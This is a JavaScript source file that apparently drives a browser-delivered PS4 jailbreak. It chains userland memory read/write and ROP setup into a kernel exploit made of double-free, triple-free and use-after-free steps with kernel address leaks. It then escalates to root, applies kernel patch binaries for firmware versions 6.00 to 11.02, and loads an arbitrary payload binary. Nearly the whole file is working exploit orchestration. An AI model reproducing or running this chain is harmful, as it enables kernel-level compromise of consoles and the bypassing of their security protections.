function load_script(src, remote = true, transfer = []) {
  return new Promise((resolve, reject) => {
    const script = document.createElement("script");
    script.src = src;
    script.onload = resolve;
    script.onerror = reject;
    document.head.appendChild(script);
  });
}

async function doJb() {
  await load_script("src/misc.js");

  try {
    version.init();
    switch (version.console) {
      case 4:
        await load_script("src/ps4/constants.js");
        await load_script("src/ps4/userland.js");
        break;
      case 5:
        //TODO
        break;
      default:
        logger.info(`Unsupported console ${version.console}`);
    }

    logger.info("===USERLAND===");

    let rw = undefined;
    if (arw.master === undefined) {
      rw = await init_rw();
    }

    init_arw(rw);
    init_rop();
    init_syscalls();

    logger.info("===END===");

    await load_script("src/loader.js");
    await load_script("src/workers.js");

    switch (version.console) {
      case 4:
        await load_script("src/ps4/kernel.js");
        break;
      case 5:
        //TODO
        break;
      default:
        logger.info(`Unsupported console ${version.console}`);
    }

    await load_script(`src/${exploitChain}.js`);

    logger.info(`===${exploitChain.toUpperCase()}===`);

    try {
      if (exploitChain == "lapse") {
        init();
        await setup();
        await double_free_reqs2();
        leak_kaddrs();
        double_free_reqs1();
        make_karw();

        // Increase reference counts for the pipes
        inc_karw_pipe_refcnt();

        logger.info("Corrupted context cleanup started...");

        // Remove pktinfo pointers
        remove_pktinfo_from_so(pktopts_twins[0]);

        // Remove rthdr pointers
        remove_rthdr_from_so(pktopts_twins[1]);

        logger.info("Corrupted context cleanup completed !!");
      } else {
        init();
        await setup();
        await ucred_triple_free();
        leak_kqueue();
        await make_karw();

        inc_karw_pipe_refcnt();

        logger.info("Corrupted context cleanup started...");

        // Remove rthdr pointers from triplets
        for (let i = 0; i < triplets.length; i++) {
          remove_rthdr_from_so(triplets[i]);
        }

        // Remove triple freed file from free list
        remove_uaf_file();

        logger.info("Corrupted context cleanup completed !!");
      }
    } finally {
      cleanup();
    }

    find_all_proc();

    // Avoid reapplying if already done
    if (fn.setuid.invoke(0) === -1) {
      jailbreak();

      const kpatch_hashes = {
        "600.bin":  "0926e4aad37d12795826c01c0341aac1e67daaa5d346d37a2f6179366a12eee0",
        "620.bin":  "e239de491039a189983157be063b99270b6834bcfeb8fe62092168b9c8ab4360",
        "650.bin":  "1083e8b16f1c3dbc26c94cd594a41e36642651fd400b19d7e57994fd37cba070",
        "670.bin":  "589afd201592ccefab68e460297f625ee8826fdab7a982e32c3550643903e171",
        "700.bin":  "b2793ae0c589b0746964693a5ab1795ff2516b5fcac6fa2e493814ce677b0cb7",
        "750.bin":  "70bb383269face27d5203be7aa83d0d184fd7f94b31f2403328b8cb733cc5b41",
        "800.bin":  "aa30be1ce005f10d6fdae3357e07c073bde4e0e1072514d324e1e6f71b660b2c",
        "850.bin":  "889aeea9e4d4316ca1cbbb49066faac85e90c3b0fc5bbea2126c6eac57ca977c",
        "900.bin":  "1645039fd48ec3f9b4fbbbb92daf7df5faf41e6bb8d815b4a8edb27f35fd9ae4",
        "903.bin":  "779a980d04afc6dc89ff6b77af058636904b3559734f9efe3c1d46d20dc14a73",
        "950.bin":  "d3d536b07cf9f07d91a18472255f71d83233d6b094628ced474477cd8b912608",
        "1000.bin": "954ff624c9c92ab991c3e92a93fde1583da291dfd9674e245354c7efdcd07cf8",
        "1050.bin": "fbf815d2d47a707cf788815ef11558fa6d8f718e628d508e8540417083c55e1f",
        "1100.bin": "15497a2b748dafd49bfb89c51ed048d0c5ba3c5092c5254da46dd4443f80983b",
        "1102.bin": "4634f7bcdaeea7a48307a6b0c2f0575dc131d4fcf15138c6678f18b4f19058fd",
      };
      const kpatches_rsp = await fetch(`src/ps4/patches/${constants.KPATCH}`);
      const kpatches_buf = await kpatches_rsp.arrayBuffer();
      if (!crypto?.subtle) {
        throw new Error("crypto.subtle is unavailable — ensure the exploit is served over HTTPS");
      }
      const kpatch_hash_buf = await crypto.subtle.digest("SHA-256", kpatches_buf);
      const kpatch_hash_hex = Array.from(new Uint8Array(kpatch_hash_buf)).map(b => b.toString(16).padStart(2, "0")).join("");
      if (kpatch_hash_hex !== kpatch_hashes[constants.KPATCH]) {
        throw new Error(`Kernel patch integrity check failed for ${constants.KPATCH}`);
      }
      const kpatches_u8 = new Uint8Array(kpatches_buf);

      kernel_patches(kpatches_u8);

      const bin_rsp = await fetch("src/payload.bin");
      const bin_buf = await bin_rsp.arrayBuffer();
      const bin_u8 = new Uint8Array(bin_buf);

      load_bin(bin_u8);
    }

    logger.info("===END===");
  } catch (e) {
    logger.error(e.message);
    logger.error(e.stack);
    //mem.free_all();
  }
}
